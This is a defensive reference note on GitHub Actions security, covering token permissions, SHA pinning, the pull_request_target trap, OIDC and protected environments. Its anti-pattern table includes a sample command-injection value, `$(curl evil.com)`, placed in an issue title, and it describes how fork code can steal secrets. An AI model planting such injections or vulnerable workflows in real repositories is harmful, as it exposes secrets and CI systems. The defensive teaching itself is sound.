---
title: GitHub Actions Security
type: concept
domain: github
status: active
tags:
  - github
  - github/actions
  - github/security
aliases:
  - Actions Security
  - GITHUB_TOKEN
  - OIDC
  - pull_request_target
  - Action Pinning
---

# GitHub Actions Security

## 1. What It Is
**GitHub Actions Security** encompasses the defensive architectural practices, permission models, credential boundaries, and threat mitigation strategies required to run CI/CD workflows safely. It protects repositories against supply-chain poisoning, credential theft, malicious code execution in pull requests, and unauthorized deployment access.

---

## 2. Mental Model
Think of a CI runner as an **untrusted compute sandbox**. Any pull request opened by an external contributor can introduce arbitrary code into tests or build scripts. If that runner has access to production cloud credentials or a write-privileged token, an attacker can exfiltrate keys, tamper with release artifacts, or pivot into production cloud infrastructure.

```
External PR (Untrusted Code) ──► [Runner Sandbox] ──► [Cloud Production / Secrets]
                                         ▲
                                 SECURITY GATES:
                        1. Least-Privilege GITHUB_TOKEN
                        2. Environment Protection Rules
                        3. OpenID Connect (No Static Keys)
                        4. Immutable Action Commit SHAs
```

---

## 3. Threat Matrix & Defense Flow

```mermaid
flowchart TD
    subgraph AttackVectors ["Supply Chain & CI Threat Vectors"]
        A1["Compromised External Action (@v4 Tag Replaced)"]
        A2["Malicious Fork PR extracting Secrets"]
        A3["Leaked Long-Lived AWS/GCP Access Keys"]
        A4["Default Over-Privileged GITHUB_TOKEN"]
    end

    subgraph Defenses ["Architectural Defenses"]
        D1["Pin Action to Full 40-char Commit SHA"]
        D2["Use 'pull_request' (No Secrets) or Isolate 'pull_request_target'"]
        D3["OIDC (OpenID Connect) Short-Lived JWT Tokens"]
        D4["Explicit 'permissions:' block (Least Privilege)"]
    end

    A1 --> D1
    A2 --> D2
    A3 --> D3
    A4 --> D4
```

---

## 4. The 5 Essential Security Pillars

### 1. Scoping the `GITHUB_TOKEN`
By default, GitHub can provide a read/write token to workflows. Always explicitly declare the **principle of least privilege** at the workflow or job level:
```yaml
# Best Practice: Top-level default is read-only
permissions:
  contents: read

jobs:
  deploy:
    runs-on: ubuntu-latest
    permissions:
      contents: read
      id-token: write      # Required for OIDC
      pull-requests: write # To comment on PRs
    steps: ...
```

### 2. Action Pinning (Supply Chain Protection)
Never reference third-party actions using mutable Git tags like `@v1` or `@v4`. If an attacker compromises the action author's account, they can point `@v4` to a malicious commit:
```yaml
# Vulnerable to tag hijacking:
- uses: actions/checkout@v4

# Secure: Pinned to immutable full commit SHA with comment:
- uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
```

### 3. The `pull_request` vs `pull_request_target` Trap
- **`on: pull_request`**:
  - Runs in the context of the **untrusted merge commit** from the fork.
  - Does **NOT** have access to repository secrets. `GITHUB_TOKEN` is strictly read-only. Safe for running tests on public contributions.
- **`on: pull_request_target`**:
  - Runs in the context of the **base repository default branch**.
  - Has access to **repository secrets** and write tokens.
  - **CRITICAL VULNERABILITY**: If a `pull_request_target` workflow checks out the untrusted fork PR code (`ref: ${{ github.event.pull_request.head.sha }}`) and runs build/test commands, the untrusted code can steal repository secrets.

### 4. OIDC (OpenID Connect) vs Static Credentials
Never store static, long-lived cloud keys (e.g., `AWS_ACCESS_KEY_ID` and `AWS_SECRET_ACCESS_KEY`) in GitHub Secrets:
- Use GitHub's **OIDC provider**. The runner requests a cryptographically signed, short-lived JWT token containing claims (repository, branch, environment).
- The cloud provider (AWS IAM, GCP Workload Identity, Azure AD) validates the token signature and exchanges it for a temporary (1-hour) role session. No static keys exist to be leaked.

### 5. Environment Secrets & Approvals
Protect production deployments by defining **GitHub Environments**:
- Store production API keys and database strings inside an `environment: production`.
- Enforce **Required Reviewers**: Deployment pauses until designated platform leads manually approve the run in the GitHub UI.
- Restrict deployments to the `main` branch only.

---

## 5. Common Mistakes & Anti-Patterns

| Vulnerability | Mechanism | Remediated Architecture |
| :--- | :--- | :--- |
| **Echoing Secrets in Logs** | Running `echo "KEY=$SECRET" >> config.env` prints secret to public stdout. | Never echo secrets; pass via environment variables or write to file using masked steps. |
| **Script Injection via Context Expressions** | `run: echo "${{ github.event.issue.title }}"` allows shell command injection (`$(curl evil.com)`). | Pass GitHub context expressions into step `env:` variables first, then reference via shell `$TITLE`. |
| **Over-permissive Self-Hosted Runners** | Public repositories using self-hosted runners allow arbitrary internet users to execute code on internal networks. | **Never** use self-hosted runners on public repositories; use ephemeral GitHub-hosted runners. |
| **Unreviewed Pull Requests Running CI** | Malicious cryptomining PRs consume organization CI quotas. | Set repository setting: "Require approval for all outside collaborators before running workflows". |

---

## 6. Related Concepts & Cross-Links
- `[[GitHub Actions Architecture]]` — Core workflow, job, and runner infrastructure.
- `[[GitHub Security Ecosystem]]` — Dependabot, Secret Scanning, and CodeQL integration.
- `[[GitHub Permissions & Access Control]]` — Repository and environment privilege tiers.
- `[[Branch Protection & Rulesets]]` — Status check gates and deployment rules.

---

## 7. One-Minute Revision
- Always scope `permissions:` explicitly; default to `contents: read`.
- **Pin all external actions to full 40-character commit SHAs** to prevent supply-chain poisoning.
- **Never checkout untrusted PR code in `pull_request_target`** workflows that possess secrets.
- Replace static cloud credentials with **OIDC (OpenID Connect)** for temporary, keyless authentication.
- Guard production credentials with **GitHub Environments** requiring manual human sign-off.
